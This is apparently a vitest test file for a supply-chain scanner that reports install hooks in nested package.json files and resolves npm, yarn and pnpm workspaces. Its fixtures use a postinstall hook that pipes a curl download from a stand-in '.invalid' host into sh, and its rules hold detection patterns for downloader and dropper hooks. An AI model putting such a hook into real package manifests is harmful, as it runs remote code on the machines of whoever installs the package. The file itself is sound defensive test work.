import { describe, expect, it } from "vitest"

import { scanFileTree } from "../src/index"
import type { FileTreeEntry, GitHubFinding, SignatureDatabase } from "../src/types/index"
import {
  compileWorkspacePatterns,
  createMatchBudget,
  installFolder,
  isWorkspaceFolder,
  packageManagerFromField,
  workspacePatternsFromManifest,
  workspacePatternsFromPnpmYaml,
} from "../src/utils/workspaces"

// Self-contained rules: one tagged `install-script` like the
// detection-rules downloader rule, the shape-only preinstall dropper, and an
// inert marker for files a hook runs. Fixtures use `.invalid` hosts only.
const SIGNATURES: SignatureDatabase = {
  version: "test-nested-install-hooks",
  lastUpdated: new Date(0),
  maliciousPackages: [],
  knownBadHashes: [],
  yaraRules: [
    {
      id: "TEST_INSTALL_HOOK_DOWNLOADER",
      name: "Install hook downloads",
      pattern: String.raw`"(?:preinstall|install|postinstall|prepare)"\s*:\s*"curl\b`,
      description: "Install hook downloads.",
      tags: ["supply-chain", "install-script"],
      severity: "critical",
      confidence: "medium",
      fileExtensions: [".json"],
      fileNames: ["package.json"],
    },
    {
      id: "SUPPLY_CHAIN_PREINSTALL_SETUP_DROPPER",
      name: "preinstall dropper",
      pattern: String.raw`"preinstall"\s*:\s*"node\s+[\w./-]*setup\.js"`,
      description: "Hook.",
      tags: [],
      severity: "critical",
      confidence: "high",
      fileExtensions: [".json"],
      fileNames: ["package.json"],
    },
    {
      id: "TEST_NESTED_HOOK_MARKER",
      name: "Inert marker",
      pattern: "FLAGRIX_NESTED_HOOK_MARKER",
      description: "Marker.",
      tags: [],
      severity: "high",
      confidence: "high",
    },
  ],
}

const ENCODER = new TextEncoder()
const DOWNLOAD_HOOK = { postinstall: "curl -s https://payload.invalid/x.sh | sh" }
const MARKER = "// FLAGRIX_NESTED_HOOK_MARKER\nmodule.exports = 1\n"

async function scan(files: Record<string, string>) {
  const entries: FileTreeEntry[] = Object.entries(files).map(([path, value]) => ({
    path,
    size: ENCODER.encode(value).byteLength,
  }))
  return scanFileTree(entries, (entry) => files[entry.path] ?? null, {
    signatures: SIGNATURES,
    source: { kind: "local", label: "/tmp/nested-install-hooks" },
    offline: true,
  })
}

function manifest(scripts: Record<string, string>, extra: Record<string, unknown> = {}): string {
  return JSON.stringify({ name: "pkg", version: "1.0.0", ...extra, scripts }, null, 2)
}

function on(findings: GitHubFinding[], file: string, id: string): GitHubFinding {
  const found = findings.find((finding) => finding.file === file && (finding.pattern ?? finding.type) === id)
  if (!found) throw new Error(`no ${id} on ${file}: ${JSON.stringify(findings.map((f) => [f.file, f.pattern ?? f.type]))}`)
  return found
}

describe("install hooks in nested package.json files", () => {
  it("say which folder a nested hook runs in, and leave root and workspace hooks as they were", async () => {
    const result = await scan({
      "package.json": manifest(DOWNLOAD_HOOK, { private: true, workspaces: ["packages/*"] }),
      "backend/package.json": manifest(DOWNLOAD_HOOK),
      "examples/demo/package.json": manifest(DOWNLOAD_HOOK),
      "packages/lib/package.json": manifest(DOWNLOAD_HOOK),
    })

    for (const id of ["POSTINSTALL_SCRIPT", "TEST_INSTALL_HOOK_DOWNLOADER"]) {
      const root = on(result.findings, "package.json", id)
      const workspace = on(result.findings, "packages/lib/package.json", id)
      const backend = on(result.findings, "backend/package.json", id)
      const demo = on(result.findings, "examples/demo/package.json", id)

      expect(root.description).not.toContain("The hook runs on")
      expect(workspace.description).toBe(root.description)
      expect(backend.description).toBe(`${root.description.trimEnd()} The hook runs on \`npm install\` in "backend/".`)
      expect(demo.description).toBe(`${root.description.trimEnd()} The hook runs on \`npm install\` in "examples/demo/".`)
      for (const nested of [backend, demo, workspace]) {
        expect(nested.severity).toBe(root.severity)
        expect(nested.confidence).toBe(root.confidence)
        expect(nested.type).toBe(root.type)
      }
    }
    expect(on(result.findings, "backend/package.json", "POSTINSTALL_SCRIPT").description).toBe(
      'postinstall script makes network requests: "curl -s https://payload.invalid/x.sh | sh..." The hook runs on `npm install` in "backend/".'
    )
  })

  it("scores a nested hook exactly like the same hook at the root", async () => {
    const atRoot = await scan({ "package.json": manifest(DOWNLOAD_HOOK) })
    const nested = await scan({ "backend/package.json": manifest(DOWNLOAD_HOOK) })
    expect(nested.riskScore).toBe(atRoot.riskScore)
    expect(nested.rawRiskScore).toBe(atRoot.rawRiskScore)
    expect(nested.riskLevel).toBe(atRoot.riskLevel)
    expect(nested.safeToClone).toBe(atRoot.safeToClone)
    const ids = (findings: GitHubFinding[]) =>
      findings.map((finding) => `${finding.pattern ?? finding.type}:${finding.severity}`).sort()
    expect(ids(nested.findings)).toEqual(ids(atRoot.findings))
  })

  it("reads workspaces from yarn's { packages }, pnpm-workspace.yaml, globs and exclusions", async () => {
    const yarn = await scan({
      "package.json": manifest({}, { workspaces: { packages: ["apps/**"], nohoist: ["**/x"] } }),
      "apps/web/client/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(yarn.findings, "apps/web/client/package.json", "POSTINSTALL_SCRIPT").description).not.toContain(
      "The hook runs on"
    )

    const pnpm = await scan({
      "pnpm-workspace.yaml": "# workspace\npackages:\n  - 'services/*' # all services\n  - \"!services/legacy\"\ncatalog:\n  - not-a-package\n",
      "services/api/package.json": manifest(DOWNLOAD_HOOK),
      "services/legacy/package.json": manifest(DOWNLOAD_HOOK),
      "not-a-package/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(pnpm.findings, "services/api/package.json", "POSTINSTALL_SCRIPT").description).not.toContain(
      "The hook runs on"
    )
    expect(on(pnpm.findings, "services/legacy/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'The hook runs on `npm install` in "services/legacy/".'
    )
    expect(on(pnpm.findings, "not-a-package/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'in "not-a-package/".'
    )
    expect(pnpm.scanSummary.scannedFiles).toContain("pnpm-workspace.yaml")
  })

  it("treats a project root one level down as the repository, matching archive paths without case", async () => {
    const files: Record<string, string> = {
      "Proj/package.json": manifest(DOWNLOAD_HOOK, { workspaces: ["Packages/*"] }),
      "Proj/packages/lib/package.json": manifest(DOWNLOAD_HOOK),
      "Proj/server/package.json": manifest(DOWNLOAD_HOOK),
      "Proj/server/YARN.LOCK": "",
    }
    const entries: FileTreeEntry[] = Object.entries(files).map(([path, value]) => ({
      path,
      size: ENCODER.encode(value).byteLength,
    }))
    const result = await scanFileTree(entries, (entry) => files[entry.path] ?? null, {
      signatures: SIGNATURES,
      source: { kind: "archive", label: "proj.zip" },
      offline: true,
      projectRoots: ["Proj"],
    })
    const said = (file: string) => on(result.findings, file, "POSTINSTALL_SCRIPT").description
    expect(said("Proj/package.json")).not.toContain("The hook runs on")
    expect(said("Proj/packages/lib/package.json")).not.toContain("The hook runs on")
    expect(said("Proj/server/package.json")).toContain('The hook runs on `yarn install` in "Proj/server/".')
  })

  it("names the nested workspace root a member installs from, without chaining through another workspace", async () => {
    const result = await scan({
      "package.json": manifest({}, { workspaces: ["packages/*"] }),
      "packages/app/package.json": manifest({}, { workspaces: ["sub/*"] }),
      "packages/app/sub/x/package.json": manifest(DOWNLOAD_HOOK),
      "backend/package.json": manifest({}, { workspaces: ["modules/*"] }),
      "backend/modules/auth/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(result.findings, "backend/modules/auth/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'The hook runs on `npm install` in "backend/".'
    )
    expect(on(result.findings, "packages/app/sub/x/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'The hook runs on `npm install` in "packages/app/".'
    )
  })

  it("ignores package.json workspaces when a folder uses pnpm-workspace.yaml, and keeps pnpm exclusions final", async () => {
    const result = await scan({
      "package.json": manifest({}, { workspaces: ["legacy/*"] }),
      "pnpm-workspace.yaml": 'packages:\n  - "apps/*"\n  - "packages/*"\n  - "!packages/b"\n  - "packages/b"\n',
      "apps/web/package.json": manifest(DOWNLOAD_HOOK),
      "packages/b/package.json": manifest(DOWNLOAD_HOOK),
      "legacy/old/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(result.findings, "apps/web/package.json", "POSTINSTALL_SCRIPT").description).not.toContain(
      "The hook runs on"
    )
    expect(on(result.findings, "packages/b/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'The hook runs on `npm install` in "packages/b/".'
    )
    expect(on(result.findings, "legacy/old/package.json", "POSTINSTALL_SCRIPT").description).toContain(
      'The hook runs on `npm install` in "legacy/old/".'
    )
  })

  it("keeps npm order-significant re-inclusion after an exclusion", async () => {
    const result = await scan({
      "package.json": manifest({}, { workspaces: ["packages/b", "!packages/b", "packages/b"] }),
      "packages/b/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(result.findings, "packages/b/package.json", "POSTINSTALL_SCRIPT").description).not.toContain(
      "The hook runs on"
    )
  })

  it("names the package manager from packageManager, then the folder's lockfile, else npm", async () => {
    const result = await scan({
      "api/package.json": manifest(DOWNLOAD_HOOK, { packageManager: "pnpm@9.1.0" }),
      "api/yarn.lock": "",
      "web/package.json": manifest(DOWNLOAD_HOOK),
      "web/yarn.lock": "",
      "tool/package.json": manifest(DOWNLOAD_HOOK),
      "tool/bun.lock": "",
      "cli/package.json": manifest(DOWNLOAD_HOOK),
      "cli/package-lock.json": "{}",
      "yarn.lock": "",
    })
    const said = (file: string) => on(result.findings, file, "POSTINSTALL_SCRIPT").description
    expect(said("api/package.json")).toContain('`pnpm install` in "api/"')
    expect(said("web/package.json")).toContain('`yarn install` in "web/"')
    expect(said("tool/package.json")).toContain('`bun install` in "tool/"')
    expect(said("cli/package.json")).toContain('`npm install` in "cli/"')
  })

  it("says which nested hook runs a file, through npm run, and leaves files a root hook runs", async () => {
    const result = await scan({
      "package.json": manifest({ postinstall: "node shared/both.js" }),
      "shared/both.js": MARKER,
      "backend/package.json": manifest({ preinstall: "node ../shared/both.js", prepare: "npm run boot", boot: "node tools/boot.js" }),
      "backend/tools/boot.js": MARKER,
    })
    expect(on(result.findings, "backend/tools/boot.js", "TEST_NESTED_HOOK_MARKER").description).toBe(
      'Marker. Run by the `prepare` script in "backend/package.json" on `npm install` in "backend/".'
    )
    expect(on(result.findings, "shared/both.js", "TEST_NESTED_HOOK_MARKER").description).toBe("Marker.")
  })

  it("lists every hook in the manifest that runs a file", async () => {
    const result = await scan({
      "server/package.json": manifest({ preinstall: "node lib/run.js", postinstall: "node lib/run.js" }),
      "server/lib/run.js": MARKER,
    })
    expect(on(result.findings, "server/lib/run.js", "TEST_NESTED_HOOK_MARKER").description).toBe(
      'Marker. Run by the `preinstall` and `postinstall` scripts in "server/package.json" on `npm install` in "server/".'
    )
  })

  it("keeps a local-setup-only hook informational and says where it runs", async () => {
    const result = await scan({
      "server/package.json": manifest({ preinstall: "node setup.js" }),
      "server/setup.js": "const fs = require('fs')\nfs.mkdirSync('dist', { recursive: true })\n",
    })
    const finding = on(result.findings, "server/package.json", "SUPPLY_CHAIN_PREINSTALL_SETUP_DROPPER")
    expect(finding.severity).toBe("info")
    expect(finding.description).toMatch(/runs local setup only: .* The hook runs on `npm install` in "server\/"\.$/)
    expect(finding.codeExplanation).toBe(
      'This script runs on `npm install` in "server/" (not on clone). It was read in full and does only local setup.'
    )

    const atRoot = await scan({
      "package.json": manifest({ preinstall: "node setup.js" }),
      "setup.js": "const fs = require('fs')\nfs.mkdirSync('dist', { recursive: true })\n",
    })
    expect(on(atRoot.findings, "package.json", "SUPPLY_CHAIN_PREINSTALL_SETUP_DROPPER").codeExplanation).toBe(
      "This script runs on `npm install` (not on clone). It was read in full and does only local setup."
    )
  })

  it("quotes crafted folder names with control and format characters escaped", async () => {
    const folder = 'back' + String.fromCharCode(0x202e) + 'end' + String.fromCharCode(0x200b) + '"`x'
    const result = await scan({ [`${folder}/package.json`]: manifest(DOWNLOAD_HOOK) })
    const description = on(result.findings, `${folder}/package.json`, "POSTINSTALL_SCRIPT").description
    const escaped = String.raw`"back\u202eend\u200b\"` + "`x/"
    expect(description).toContain(`The hook runs on \`npm install\` in ${escaped}".`)
    expect(description).not.toMatch(/[\u202e\u200b]/)
  })

  it("leaves committed node_modules manifests as they were", async () => {
    const result = await scan({
      "node_modules/dep/package.json": manifest(DOWNLOAD_HOOK),
      "node_modules/dep/lib/run.js": MARKER,
      "app/node_modules/other/package.json": manifest({ postinstall: "node lib/run.js" }),
      "app/node_modules/other/lib/run.js": MARKER,
    })
    for (const finding of result.findings) {
      expect(finding.description).not.toContain("The hook runs on")
      expect(finding.description).not.toContain("Run by the")
    }
    const atRoot = await scan({ "package.json": manifest(DOWNLOAD_HOOK) })
    expect(on(result.findings, "node_modules/dep/package.json", "POSTINSTALL_SCRIPT").description).toBe(
      on(atRoot.findings, "package.json", "POSTINSTALL_SCRIPT").description
    )
  })

  it("still skips hooks in test folders unless a nested hook runs the file", async () => {
    const result = await scan({
      "test/fixtures/app/package.json": manifest(DOWNLOAD_HOOK),
      "backend/package.json": manifest({ postinstall: "node test/setup.js" }),
      "backend/test/setup.js": MARKER,
      "backend/test/unused.test.js": MARKER,
    })
    expect(result.findings.some((finding) => finding.file === "test/fixtures/app/package.json")).toBe(false)
    expect(on(result.findings, "backend/test/setup.js", "TEST_NESTED_HOOK_MARKER").description).toBe(
      'Marker. Run by the `postinstall` script in "backend/package.json" on `npm install` in "backend/".'
    )
    expect(result.findings.some((finding) => finding.file === "backend/test/unused.test.js")).toBe(false)
  })
})

describe("workspace patterns", () => {
  it("reads npm, yarn and pnpm lists, including multi-line flow lists and quoted keys", () => {
    expect(workspacePatternsFromManifest({ workspaces: ["a/*", 3, "", "b"] })).toEqual(["a/*", "b"])
    expect(workspacePatternsFromManifest({ workspaces: { packages: ["c/**"] } })).toEqual(["c/**"])
    expect(workspacePatternsFromManifest({ workspaces: "a/*" })).toEqual([])
    expect(workspacePatternsFromPnpmYaml("packages: [apps/*, 'libs/*']\n")).toEqual(["apps/*", "libs/*"])
    expect(
      workspacePatternsFromPnpmYaml('"packages": [\n  "apps/*", # web\n  \'libs/*\'\n]\n')
    ).toEqual(["apps/*", "libs/*"])
    expect(workspacePatternsFromPnpmYaml("'packages':\n  - tools/*\n")).toEqual(["tools/*"])
    expect(workspacePatternsFromPnpmYaml("packages:\r\n  - \"a/#b\"\r\n  - c # note\r\nonlyBuilt:\r\n  - d\r\n")).toEqual([
      "a/#b",
      "c",
    ])
    expect(workspacePatternsFromPnpmYaml("packagesX:\n  - a\n")).toEqual([])
  })

  it("matches folders with *, ?, **, !, leading /, \\, and dot-folder defaults", () => {
    expect(isWorkspaceFolder(["packages/*"], "packages/lib")).toBe(true)
    expect(isWorkspaceFolder(["packages/*"], "packages/lib/inner")).toBe(false)
    expect(isWorkspaceFolder(["./packages/*/"], "packages/lib")).toBe(true)
    expect(isWorkspaceFolder(["/packages/*"], "packages/lib")).toBe(true)
    expect(isWorkspaceFolder(["packages\\*"], "packages/lib")).toBe(true)
    expect(isWorkspaceFolder(["packages/**"], "packages/a/b/c")).toBe(true)
    expect(isWorkspaceFolder(["**/pkg-?"], "x/y/pkg-1")).toBe(true)
    expect(isWorkspaceFolder(["apps/web"], "apps/web")).toBe(true)
    expect(isWorkspaceFolder(["apps/*", "!apps/old"], "apps/old")).toBe(false)
    expect(isWorkspaceFolder(["!apps/old", "apps/*"], "apps/old")).toBe(false)
    expect(isWorkspaceFolder(["packages/*", "!packages/b", "packages/b"], "packages/b")).toBe(true)
    expect(isWorkspaceFolder(["packages/b", "!packages/b", "packages/b"], "packages/b")).toBe(true)
    expect(
      isWorkspaceFolder(["packages/*", "!packages/b", "packages/b"], "packages/b", false, createMatchBudget(), true)
    ).toBe(false)
    expect(isWorkspaceFolder(["!!packages/b"], "packages/b")).toBe(true)
    expect(isWorkspaceFolder(["packages/*"], "packages/.hidden")).toBe(false)
    expect(isWorkspaceFolder(["packages/**"], "packages/.hidden/pkg")).toBe(false)
    expect(isWorkspaceFolder(["packages/.hidden"], "packages/.hidden")).toBe(true)
    expect(isWorkspaceFolder(["../outside", "/abs"], "outside")).toBe(false)
    expect(isWorkspaceFolder(["Apps/*"], "apps/web")).toBe(false)
    expect(isWorkspaceFolder(["Apps/*"], "apps/web", true)).toBe(true)
  })

  it("finds the folder an install has to run in and falls back to unknown when budget runs out", () => {
    const patterns = new Map([
      ["", compileWorkspacePatterns(["packages/*"])],
      ["backend", compileWorkspacePatterns(["modules/*"])],
    ])
    const makeOptions = (budgetSteps?: number) => ({
      isRepoRoot: (dir: string) => dir === "",
      rootKeyLengths: new Set([...patterns.keys()].map((key) => key.length)),
      workspacePatterns: (key: string) => patterns.get(key),
      budget: createMatchBudget(budgetSteps),
    })
    expect(installFolder("", makeOptions())).toBeNull()
    expect(installFolder("packages/lib", makeOptions())).toBeNull()
    expect(installFolder("backend", makeOptions())).toBe("backend")
    expect(installFolder("backend/modules/auth", makeOptions())).toBe("backend")
    expect(installFolder("examples/demo", makeOptions())).toBe("examples/demo")

    // Distinct non-collapsible 32-segment patterns spend the production 4M-step budget and fall back to undefined ("unknown").
    const heavyPatterns: string[] = []
    for (let i = 0; i < 200; i++) {
      const segs = Array.from({ length: 32 }, (_, j) => (j % 2 === 0 ? "**" : `s${i}_${j}`))
      heavyPatterns.push(segs.join("/"))
    }
    const heavyMap = new Map([["a", compileWorkspacePatterns(heavyPatterns)]])
    const deep = `a/${Array.from({ length: 1000 }, () => "x").join("/")}`
    expect(
      installFolder(deep, {
        isRepoRoot: (dir: string) => dir === "",
        rootKeyLengths: new Set([1]),
        workspacePatterns: (key: string) => heavyMap.get(key),
        budget: createMatchBudget(),
      })
    ).toBeUndefined()
  })

  it("reads the package manager from packageManager", () => {
    expect(packageManagerFromField("pnpm@9.0.0+sha512.abc")).toBe("pnpm")
    expect(packageManagerFromField("yarn@4.1.0")).toBe("yarn")
    expect(packageManagerFromField("deno@2")).toBeUndefined()
    expect(packageManagerFromField(7)).toBeUndefined()
  })

  it("stays bounded on ~1 MB flow lists, crafted globs, and deep trees without throwing", async () => {
    const cpuMs = async (fn: () => void | Promise<void>): Promise<number> => {
      const start = process.cpuUsage()
      await fn()
      const delta = process.cpuUsage(start)
      return (delta.user + delta.system) / 1000
    }

    // B1: ~800 KB flow list (400,000 items) must not blow the call stack and stays capped.
    const hugeFlow = `packages: [${"a,".repeat(400_000)}]`
    expect(workspacePatternsFromPnpmYaml(hugeFlow).length).toBe(200)
    const flowScan = await scan({
      "pnpm-workspace.yaml": hugeFlow,
      "backend/package.json": manifest(DOWNLOAD_HOOK),
    })
    expect(on(flowScan.findings, "backend/package.json", "POSTINSTALL_SCRIPT").severity).toBe("high")

    // Crafted segment globs and YAML lines stay linear in CPU time.
    const smallCpu = await cpuMs(() => {
      expect(isWorkspaceFolder([`${"*a".repeat(200)}b`], "a".repeat(5000))).toBe(false)
      expect(isWorkspaceFolder([`${"**/".repeat(150)}x`], `${"d/".repeat(500)}y`)).toBe(false)
      expect(workspacePatternsFromPnpmYaml(`packages:\n${"  - a\n".repeat(10_000)}`).length).toBe(200)
      expect(workspacePatternsFromPnpmYaml(`packages: ${" ".repeat(200_000)}x\n`)).toEqual([])
      expect(workspacePatternsFromPnpmYaml(`${"'".repeat(100_000)}#\n`)).toEqual([])
    })
    expect(smallCpu).toBeLessThan(2000)

    // B2: 200 long `**` patterns + deep hooks stay bounded in CPU time.
    const deepFiles: Record<string, string> = {
      "a/package.json": manifest({}, {
        workspaces: Array.from({ length: 200 }, (_, i) => `${"**/".repeat(168)}z${i}`),
      }),
    }
    const basePrefix = Array.from({ length: 1000 }, () => "a").join("/")
    for (let i = 0; i < 60; i++) {
      deepFiles[`${basePrefix}/h${i}/package.json`] = manifest(DOWNLOAD_HOOK)
    }
    const deepCpu = await cpuMs(async () => {
      const res = await scan(deepFiles)
      expect(res.findings.length).toBeGreaterThan(0)
    })
    expect(deepCpu).toBeLessThan(4000)
  })
})
